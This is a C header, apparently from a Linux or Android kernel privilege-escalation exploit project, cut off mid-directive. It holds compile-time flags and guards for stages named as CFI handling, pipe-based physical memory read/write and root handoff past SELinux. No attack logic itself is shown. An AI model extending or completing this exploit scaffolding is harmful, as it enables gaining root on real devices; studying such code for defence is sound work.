#ifndef COMMON_H
#define COMMON_H

#ifndef RMG_DIAG_THREAD_AFFINITY_TRACE
#define RMG_DIAG_THREAD_AFFINITY_TRACE 0
#endif

#define _GNU_SOURCE

#include "offset.h"

#define PAGE_SHIFT 12
#define PAGE_SIZE (1UL << PAGE_SHIFT)
#define KS_PAGE_SIZE 4096
#define KS_PAGE_MASK 0xfffULL

#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <linux/memfd.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/select.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/uio.h>
#include <sys/un.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "kernelsnitch/utils.h"

#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
void rmg_diag_checkpoint_reset(void);
void rmg_diag_checkpoint_defer(int defer);
void rmg_diag_checkpoint(const char *stage, unsigned long long value1,
                         unsigned long long value2);
void rmg_diag_checkpoint_text(const char *stage,
                              unsigned long long value1,
                              unsigned long long value2,
                              const char *text);
/* Bypass checkpoint deferral for explicitly selected critical-path samples. */
void rmg_diag_checkpoint_force(const char *stage,
                               unsigned long long value1,
                               unsigned long long value2);
void rmg_diag_checkpoint_text_force(const char *stage,
                                    unsigned long long value1,
                                    unsigned long long value2,
                                    const char *text);
#endif
void rmg_diag_thread_affinity_snapshot(const char *role, int route_attempt,
                                       int requested_cpu, int selected_cpu,
                                       int pin_errno);

/* Instrument the controlled mm collector without selecting the separate
 * mmcollect-only run mode in main.c. */
#if (defined(RMG_DIAG_CONTROLLED_MM) && RMG_DIAG_CONTROLLED_MM) || \
    (defined(RMG_DIAG_CONTROLLED_MM_TRACE) && RMG_DIAG_CONTROLLED_MM_TRACE)
#define RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE 1
#else
#define RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE 0
#endif

#ifndef RMG_DIAG_CONTROLLED_MM_RESOURCE_TRACE
#define RMG_DIAG_CONTROLLED_MM_RESOURCE_TRACE 0
#endif
#if RMG_DIAG_CONTROLLED_MM_RESOURCE_TRACE && \
    (!RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG)
#error "controlled-mm resource trace requires the active collector trace and durable checkpoints"
#endif

#ifndef RMG_DIAG_CONTROLLED_MM_CLOSE_TRACE
#define RMG_DIAG_CONTROLLED_MM_CLOSE_TRACE 0
#endif
#if RMG_DIAG_CONTROLLED_MM_CLOSE_TRACE && \
    (!RMG_DIAG_CONTROLLED_MM_RESOURCE_TRACE || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG)
#error "controlled-mm close trace requires resource tracing and durable checkpoints"
#endif

#ifndef RMG_DIAG_CONTROLLED_MM_IMMEDIATE_CLOSE
#define RMG_DIAG_CONTROLLED_MM_IMMEDIATE_CLOSE 0
#endif
#if RMG_DIAG_CONTROLLED_MM_IMMEDIATE_CLOSE && \
    (!RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE || \
     !RMG_DIAG_CONTROLLED_MM_RESOURCE_TRACE || \
     !RMG_DIAG_CONTROLLED_MM_CLOSE_TRACE || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG)
#error "immediate-close control requires active collector, resource/close traces, and durable checkpoints"
#endif

#ifndef RMG_DIAG_CONTROLLED_MM_MATCH_HINTS
#define RMG_DIAG_CONTROLLED_MM_MATCH_HINTS 0
#endif
#if RMG_DIAG_CONTROLLED_MM_MATCH_HINTS && \
    !RMG_DIAG_CONTROLLED_MM_IMMEDIATE_CLOSE
#error "matched hint control requires immediate-close mode"
#endif

#ifndef RMG_DIAG_CONTROLLED_MM_RETAIN_DOSE
#define RMG_DIAG_CONTROLLED_MM_RETAIN_DOSE 0
#endif
#if RMG_DIAG_CONTROLLED_MM_RETAIN_DOSE && \
    (!RMG_DIAG_CONTROLLED_MM_MATCH_HINTS || \
     !RMG_DIAG_CONTROLLED_MM_RESOURCE_TRACE || \
     !RMG_DIAG_CONTROLLED_MM_CLOSE_TRACE || \
     !defined(CONTROLLED_RECLAIM_RETAIN_DOSE) || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG)
#error "retention dose requires matched hints, resource/close traces, and durable checkpoints"
#endif
#if RMG_DIAG_CONTROLLED_MM_RETAIN_DOSE && \
    CONTROLLED_RECLAIM_RETAIN_DOSE < 1
#error "retention dose must retain at least one descriptor"
#endif

#ifndef RMG_DIAG_CONTROLLED_MM_RETAIN_SNAPSHOT_TRACE
#define RMG_DIAG_CONTROLLED_MM_RETAIN_SNAPSHOT_TRACE 0
#endif
#if RMG_DIAG_CONTROLLED_MM_RETAIN_SNAPSHOT_TRACE && \
    (!RMG_DIAG_CONTROLLED_MM_RETAIN_DOSE || \
     !RMG_DIAG_CONTROLLED_MM_RESOURCE_TRACE || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG)
#error "per-retention snapshots require the bounded retention-dose collector and durable resource checkpoints"
#endif

#ifndef RMG_DIAG_CONTROLLED_MM_TIMING_TRACE
#define RMG_DIAG_CONTROLLED_MM_TIMING_TRACE 0
#endif
#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE && \
    (!defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG)
#error "controlled-mm timing trace requires durable checkpoints"
#endif
#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE && \
    RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
#error "controlled-mm timing trace cannot be combined with active trace; active trace changes child wait behavior"
#endif

#if defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
    RMG_DIAG_CONTROLLED_RECLAIM_ONLY && \
    (!defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG)
#error "controlled-reclaim-only diagnostic requires durable checkpoints"
#endif

#ifndef RMG_DIAG_MM_CHILD_TIMEOUT_MS
#define RMG_DIAG_MM_CHILD_TIMEOUT_MS 45000
#endif
#ifndef RMG_DIAG_MM_SCAN_TIMEOUT_MS
#define RMG_DIAG_MM_SCAN_TIMEOUT_MS 180000
#endif
#ifndef RMG_DIAG_MM_SCAN_OCCUPANCY_TRACE
#define RMG_DIAG_MM_SCAN_OCCUPANCY_TRACE 0
#endif
#if RMG_DIAG_MM_SCAN_OCCUPANCY_TRACE && \
    (!defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG)
#error "mm scan occupancy trace requires durable checkpoints"
#endif
#ifndef RMG_DIAG_MM_SCAN_GROUP_OCCUPANCY_TRACE
#define RMG_DIAG_MM_SCAN_GROUP_OCCUPANCY_TRACE 0
#endif
#if RMG_DIAG_MM_SCAN_GROUP_OCCUPANCY_TRACE && \
    (!RMG_DIAG_MM_SCAN_OCCUPANCY_TRACE || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG)
#error "per-group mm occupancy trace requires aggregate occupancy tracing and durable checkpoints"
#endif
#ifndef RMG_DIAG_PIPE_PHYSRW_ONLY
#define RMG_DIAG_PIPE_PHYSRW_ONLY 0
#endif
#ifndef RMG_DIAG_PIPE_AFTER_CFI_CONTINUE
#define RMG_DIAG_PIPE_AFTER_CFI_CONTINUE 0
#endif
#ifndef RMG_DIAG_PIPE_AFTER_CFI
#define RMG_DIAG_PIPE_AFTER_CFI 0
#endif
#ifndef RMG_DIAG_CFI_FOPS_READBACK_STOP
#define RMG_DIAG_CFI_FOPS_READBACK_STOP 0
#endif
#ifndef RMG_DIAG_CFI_FOPS_PREWRITE_READBACK
#define RMG_DIAG_CFI_FOPS_PREWRITE_READBACK 0
#endif
#ifndef RMG_DIAG_CFI_FOPS_SIZE_PROBE
#define RMG_DIAG_CFI_FOPS_SIZE_PROBE 0
#endif
#ifndef RMG_DIAG_PIPE_RECLAIM_AFTER_CFI_ONLY
#define RMG_DIAG_PIPE_RECLAIM_AFTER_CFI_ONLY 0
#endif
#ifndef RMG_DIAG_PIPE_READONLY_PROOF_AFTER_CORRELATION
#define RMG_DIAG_PIPE_READONLY_PROOF_AFTER_CORRELATION 0
#endif
#ifndef RMG_DIAG_PIPE_RECLAIM_TRACE
#define RMG_DIAG_PIPE_RECLAIM_TRACE 0
#endif
#ifndef RMG_DIAG_PIPE_DRAIN_TRACE
#define RMG_DIAG_PIPE_DRAIN_TRACE 0
#endif
#ifndef RMG_DIAG_PIPE_CACHE_RECHECK
#define RMG_DIAG_PIPE_CACHE_RECHECK 0
#endif
#ifndef RMG_DIAG_PIPE_CACHE_RECHECK_INTERVAL_SLABS
#define RMG_DIAG_PIPE_CACHE_RECHECK_INTERVAL_SLABS 6
#endif
#ifndef RMG_DIAG_PIPE_CACHE_RECHECK_MIN_SLABS
#define RMG_DIAG_PIPE_CACHE_RECHECK_MIN_SLABS 24
#endif
#ifndef RMG_DIAG_PIPE_CACHE_RECHECK_CYCLES
#define RMG_DIAG_PIPE_CACHE_RECHECK_CYCLES 1
#endif
/* Explicitly permits Z1's timing-changing pipe path on a root continuation.
 * It does not skip cache identity, marker, or reversible-RW gates and does not
 * make the workqueue/SELinux root handoff rollback-safe. */
#ifndef RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL
#define RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL 0
#endif
#ifndef RMG_DIAG_PI_FUTEX_CALL_TRACE
#define RMG_DIAG_PI_FUTEX_CALL_TRACE 0
#endif
#ifndef RMG_DIAG_PIPE_PHYSRW_PROOF_AFTER_CORRELATION
#define RMG_DIAG_PIPE_PHYSRW_PROOF_AFTER_CORRELATION 0
#endif
#ifndef RMG_DIAG_CFI_POINTER_READBACK_ONLY
#define RMG_DIAG_CFI_POINTER_READBACK_ONLY 0
#endif
#if RMG_DIAG_CFI_POINTER_READBACK_ONLY && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !defined(RMG_DIAG_READINESS_ROUTE_ATTEMPTS) || \
     RMG_DIAG_READINESS_ROUTE_ATTEMPTS != 1 || \
     (defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY) || \
     (defined(RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) && \
      RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) || \
     RMG_DIAG_PIPE_AFTER_CFI || RMG_DIAG_PIPE_AFTER_CFI_CONTINUE || \
     RMG_DIAG_PIPE_PHYSRW_ONLY || \
     RMG_DIAG_PIPE_PHYSRW_PROOF_AFTER_CORRELATION || \
     RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL || \
     RMG_DIAG_PIPE_CACHE_RECHECK || \
     (defined(RMG_DIAG_USE_CUSTOM_ROOT_HELPER) && \
      RMG_DIAG_USE_CUSTOM_ROOT_HELPER))
#error "CFI pointer readback requires a bounded durable run with all write, pipe, and root continuation stages disabled"
#endif
#ifndef RMG_DIAG_URING_FIELD_TRACE
#define RMG_DIAG_URING_FIELD_TRACE 0
#endif
#ifndef RMG_DIAG_URING_FIELD_VALUE_TRACE
#define RMG_DIAG_URING_FIELD_VALUE_TRACE 0
#endif
#ifndef RMG_DIAG_URING_DELTA_FOPS_READBACK
#define RMG_DIAG_URING_DELTA_FOPS_READBACK 0
#endif
#if defined(RMG_DIAG_URING_FIELD_VALUE_TRACE) && \
    RMG_DIAG_URING_FIELD_VALUE_TRACE && \
    (!defined(RMG_DIAG_URING_FIELD_TRACE) || \
     !RMG_DIAG_URING_FIELD_TRACE)
#error "io_uring field-value trace requires the field trace"
#endif
#if defined(RMG_DIAG_URING_FIELD_TRACE) && RMG_DIAG_URING_FIELD_TRACE && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
     !defined(RMG_DIAG_FOPS_READBACK_ONLY) || \
     !RMG_DIAG_FOPS_READBACK_ONLY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     (defined(RMG_DIAG_PIPE_PHYSRW_ONLY) && \
      RMG_DIAG_PIPE_PHYSRW_ONLY))
#error "io_uring field trace requires the guarded app PI/uclamp diagnostic and durable logs"
#endif
#if defined(RMG_DIAG_URING_DELTA_FOPS_READBACK) && \
    RMG_DIAG_URING_DELTA_FOPS_READBACK && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
     !defined(RMG_DIAG_FOPS_READBACK_ONLY) || \
     !RMG_DIAG_FOPS_READBACK_ONLY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !defined(RMG_DIAG_URING_FIELD_TRACE) || \
     !RMG_DIAG_URING_FIELD_TRACE || \
     !defined(RMG_DIAG_URING_FIELD_VALUE_TRACE) || \
     !RMG_DIAG_URING_FIELD_VALUE_TRACE || \
     (defined(RMG_DIAG_PIPE_PHYSRW_ONLY) && \
      RMG_DIAG_PIPE_PHYSRW_ONLY))
#error "ring-delta fops readback requires the guarded value-trace trigger build"
#endif
#if defined(RMG_DIAG_FOPS_READBACK_ONLY) && RMG_DIAG_FOPS_READBACK_ONLY && \
    ((!defined(RMG_DIAG_CFI_ONLY) || !RMG_DIAG_CFI_ONLY) && \
     (!defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
      !RMG_DIAG_UCLAMP_TRIGGER_ONLY)) || \
    (defined(RMG_DIAG_FOPS_READBACK_ONLY) && RMG_DIAG_FOPS_READBACK_ONLY && \
     (!defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG))
#error "FOPS readback requires a bounded diagnostic and durable checkpoints"
#endif
#ifndef RMG_DIAG_FOPS_READBACK_SIZE_PROBE
#define RMG_DIAG_FOPS_READBACK_SIZE_PROBE 0
#endif
#if RMG_DIAG_FOPS_READBACK_SIZE_PROBE && \
    (!defined(RMG_DIAG_FOPS_READBACK_ONLY) || \
     !RMG_DIAG_FOPS_READBACK_ONLY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     (!((defined(RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) && \
         RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) || \
        ((defined(RMG_DIAG_PI_PROBE_ONLY) && RMG_DIAG_PI_PROBE_ONLY) && \
         (defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) && \
          RMG_DIAG_UCLAMP_TRIGGER_ONLY) && \
         (defined(RMG_DIAG_CFI_ONLY) && !RMG_DIAG_CFI_ONLY) && \
         (defined(RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) && \
          !RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) && \
         (!defined(RMG_DIAG_PIPE_AFTER_CFI) || \
          !RMG_DIAG_PIPE_AFTER_CFI) && \
         (!defined(RMG_DIAG_PIPE_AFTER_CFI_CONTINUE) || \
          !RMG_DIAG_PIPE_AFTER_CFI_CONTINUE) && \
         (!defined(RMG_DIAG_PIPE_PHYSRW_ONLY) || \
          !RMG_DIAG_PIPE_PHYSRW_ONLY) && \
         (!defined(RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL) || \
          !RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL)))))
#error "ashmem-size fops dispatch probe requires durable readback and either proof-only mode or strict PI/uclamp readback-only mode with CFI and pipe/root continuation disabled"
#endif
#if RMG_DIAG_CFI_FOPS_SIZE_PROBE && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !defined(RMG_DIAG_CFI_ONLY) || !RMG_DIAG_CFI_ONLY || \
     !defined(RMG_DIAG_FOPS_READBACK_ONLY) || \
     !RMG_DIAG_FOPS_READBACK_ONLY || \
     !RMG_DIAG_CFI_FOPS_PREWRITE_READBACK || \
     !RMG_DIAG_CFI_FOPS_READBACK_STOP || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !RMG_DIAG_PIPE_AFTER_CFI || RMG_DIAG_PIPE_AFTER_CFI_CONTINUE || \
     RMG_DIAG_PIPE_PHYSRW_ONLY || RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL)
#error "CFI-only ashmem-size probe requires guarded prewrite fops checks, durable logs, and no pipe/root continuation"
#endif
#if RMG_DIAG_THREAD_AFFINITY_TRACE && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !defined(RMG_DIAG_CFI_ONLY) || !RMG_DIAG_CFI_ONLY || \
     !defined(RMG_DIAG_FOPS_READBACK_ONLY) || \
     !RMG_DIAG_FOPS_READBACK_ONLY || \
     !RMG_DIAG_CFI_FOPS_PREWRITE_READBACK || \
     !RMG_DIAG_CFI_FOPS_READBACK_STOP || \
     !RMG_DIAG_CFI_FOPS_SIZE_PROBE || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     RMG_DIAG_PIPE_AFTER_CFI_CONTINUE || RMG_DIAG_PIPE_PHYSRW_ONLY || \
     RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL)
#error "thread-affinity trace requires the guarded CFI-only fops readback and no pipe/root continuation"
#endif
#if defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) && RMG_DIAG_UCLAMP_TRIGGER_ONLY && \
    (!defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_FOPS_READBACK_ONLY) || !RMG_DIAG_FOPS_READBACK_ONLY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG)
#error "uclamp trigger diagnostic requires PI-probe, fops-readback, and durable-log guards"
#endif
#if defined(RMG_DIAG_RAW_PAYLOAD_SNAPSHOT) && \
    RMG_DIAG_RAW_PAYLOAD_SNAPSHOT && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !defined(RMG_DIAG_COW_ONLY) || !RMG_DIAG_COW_ONLY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     (defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) && \
      RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     (defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY))
#error "raw payload snapshots require app COW-only mode with the scheduler and CFI triggers disabled"
#endif
#if defined(RMG_DIAG_UCLAMP_NICE_STEP) && RMG_DIAG_UCLAMP_NICE_STEP && \
    (!defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
     !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_FOPS_READBACK_ONLY) || \
     !RMG_DIAG_FOPS_READBACK_ONLY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG)
#error "uclamp nice-step probe requires the guarded PI/uclamp diagnostic"
#endif
#ifndef RMG_DIAG_UCLAMP_EFFECTIVE_PRIORITY_TRACE
#define RMG_DIAG_UCLAMP_EFFECTIVE_PRIORITY_TRACE 0
#endif
#ifndef RMG_DIAG_PI_OWNER_NICE1
#define RMG_DIAG_PI_OWNER_NICE1 0
#endif
#ifndef RMG_DIAG_PI_OWNER_NICE1_AFTER_CMP
#define RMG_DIAG_PI_OWNER_NICE1_AFTER_CMP 0
#endif
#if RMG_DIAG_PI_OWNER_NICE1_AFTER_CMP && !RMG_DIAG_PI_OWNER_NICE1
#error "post-CMP owner nice diagnostic requires the owner nice diagnostic"
#endif
#if defined(RMG_DIAG_UCLAMP_EFFECTIVE_PRIORITY_TRACE) && \
    RMG_DIAG_UCLAMP_EFFECTIVE_PRIORITY_TRACE && \
    (!defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG)
#error "effective-priority trace requires the guarded PI/uclamp diagnostic"
#endif
#if defined(RMG_DIAG_PI_OWNER_TARGET) && RMG_DIAG_PI_OWNER_TARGET && \
    (!defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
     !defined(RMG_DIAG_FOPS_READBACK_ONLY) || \
     !RMG_DIAG_FOPS_READBACK_ONLY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !defined(RMG_DIAG_COW_TRACE) || !RMG_DIAG_COW_TRACE || \
     !defined(RMG_DIAG_UCLAMP_NICE_STEP) || \
     !RMG_DIAG_UCLAMP_NICE_STEP)
#error "PI-owner target requires the guarded one-attempt nice-step diagnostic"
#endif
#if defined(RMG_DIAG_CONTROLLED_MM) && RMG_DIAG_CONTROLLED_MM && \
    (!defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG)
#error "controlled-mm-only diagnostic requires durable checkpoints"
#endif
#if defined(RMG_DIAG_LOAD_ONLY) && RMG_DIAG_LOAD_ONLY && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG)
#error "load-only diagnostic requires an app payload with durable checkpoints"
#endif
#if defined(RMG_DIAG_LOAD_ONLY) && RMG_DIAG_LOAD_ONLY && \
    ((defined(RMG_DIAG_CONTROLLED_MM) && RMG_DIAG_CONTROLLED_MM) || \
     (defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
      RMG_DIAG_CONTROLLED_RECLAIM_ONLY) || \
     (defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) && \
      RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     (defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY) || \
     (defined(RMG_DIAG_PIPE_HANDOFF) && RMG_DIAG_PIPE_HANDOFF))
#error "load-only diagnostic cannot be combined with an exploit route"
#endif
#if defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY && \
    (!RMG_DIAG_PIPE_AFTER_CFI || RMG_DIAG_PIPE_AFTER_CFI_CONTINUE || \
     RMG_DIAG_PIPE_PHYSRW_ONLY)
#error "CFI-only diagnostic must stop after CFI and before pipe physrw/root"
#endif
#if RMG_DIAG_CFI_FOPS_READBACK_STOP && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !defined(RMG_DIAG_CFI_ONLY) || !RMG_DIAG_CFI_ONLY || \
     !defined(RMG_DIAG_FOPS_READBACK_ONLY) || \
     !RMG_DIAG_FOPS_READBACK_ONLY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !RMG_DIAG_PIPE_AFTER_CFI || RMG_DIAG_PIPE_AFTER_CFI_CONTINUE || \
     RMG_DIAG_PIPE_PHYSRW_ONLY || \
     RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL)
#error "post-CFI fops readback stop requires CFI-only, durable logging, and no pipe/root continuation"
#endif
#if RMG_DIAG_CFI_FOPS_PREWRITE_READBACK && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !defined(RMG_DIAG_CFI_ONLY) || !RMG_DIAG_CFI_ONLY || \
     !defined(RMG_DIAG_FOPS_READBACK_ONLY) || \
     !RMG_DIAG_FOPS_READBACK_ONLY || \
     (!RMG_DIAG_CFI_FOPS_READBACK_STOP && \
      !RMG_DIAG_PIPE_RECLAIM_AFTER_CFI_ONLY && \
      !RMG_DIAG_PIPE_READONLY_PROOF_AFTER_CORRELATION) || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !RMG_DIAG_PIPE_AFTER_CFI || RMG_DIAG_PIPE_AFTER_CFI_CONTINUE || \
     RMG_DIAG_PIPE_PHYSRW_ONLY || \
     RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL)
#error "prewrite fops readback requires CFI-only, a bounded postwrite stop, durable logging, and no physical-RW/root continuation"
#endif
#if defined(RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) && \
    RMG_DIAG_CFI_PHYSRW_PROOF_ONLY && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
     !defined(RMG_DIAG_FOPS_READBACK_ONLY) || \
     !RMG_DIAG_FOPS_READBACK_ONLY || \
     (defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY) || \
     !RMG_DIAG_PIPE_AFTER_CFI || RMG_DIAG_PIPE_AFTER_CFI_CONTINUE || \
     !RMG_DIAG_PIPE_PHYSRW_ONLY || !RMG_DIAG_PIPE_RECLAIM_TRACE || \
     !RMG_DIAG_PIPE_PHYSRW_PROOF_AFTER_CORRELATION || \
     (defined(RMG_DIAG_PIPE_RECLAIM_AFTER_CFI_ONLY) && \
      RMG_DIAG_PIPE_RECLAIM_AFTER_CFI_ONLY) || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !RMG_DIAG_PI_STRICT_PLACEMENT || !RMG_DIAG_PI_DYNAMIC_BIG_ROLES)
#error "CFI physical-RW proof mode requires the guarded PI/uclamp route, post-CFI reversible proof, and no root continuation"
#endif
#if RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !RMG_DIAG_PIPE_AFTER_CFI || !RMG_DIAG_PIPE_AFTER_CFI_CONTINUE || \
     RMG_DIAG_PIPE_PHYSRW_ONLY || \
     (defined(RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) && \
      RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) || \
     (defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY) || \
     !RMG_DIAG_PIPE_RECLAIM_TRACE || !RMG_DIAG_PIPE_DRAIN_TRACE || \
     !RMG_DIAG_PIPE_CACHE_RECHECK || \
     !defined(RMG_DIAG_PIPE_PAGE_META_DURABLE) || \
     !RMG_DIAG_PIPE_PAGE_META_DURABLE || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !defined(RMG_DIAG_PIPE_RECLAIM_AFTER_CFI_ONLY) || \
     RMG_DIAG_PIPE_RECLAIM_AFTER_CFI_ONLY || \
     RMG_DIAG_PIPE_CACHE_RECHECK_INTERVAL_SLABS != 6 || \
     RMG_DIAG_PIPE_CACHE_RECHECK_MIN_SLABS != 24 || \
     RMG_DIAG_PIPE_CACHE_RECHECK_CYCLES <= 0 || \
     RMG_DIAG_PIPE_CACHE_RECHECK_CYCLES > 2 || \
     PIPE_RECLAIM_SLABS != 24)
#error "experimental root continuation is limited to the reviewed 24-slab profile, 6-slab cache interval, minimum 24-slab match, at most two cycles, durable diagnostics, and the explicit post-CFI route"
#endif
#if RMG_DIAG_PIPE_DRAIN_TRACE && \
    (!defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !RMG_DIAG_PIPE_AFTER_CFI || \
     ((!defined(RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) || \
       !RMG_DIAG_CFI_PHYSRW_PROOF_ONLY || !RMG_DIAG_PIPE_PHYSRW_ONLY) && \
      !RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL))
#error "pipe drain trace requires durable checkpoints and either the guarded proof-only path or its explicit root-continuation opt-in"
#endif
/* Cache-only rechecks are also allowed for the PIPE_PHYSRW_ONLY trace route:
 * fops.c runs run_pipe_reclaim_diagnostic() and exits through fail cleanup
 * before scratch physical read/write or root installation. */
#if RMG_DIAG_PIPE_CACHE_RECHECK && \
    (!RMG_DIAG_PIPE_RECLAIM_TRACE || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !RMG_DIAG_PIPE_AFTER_CFI || \
     ((!defined(RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) || \
       !RMG_DIAG_CFI_PHYSRW_PROOF_ONLY || !RMG_DIAG_PIPE_PHYSRW_ONLY) && \
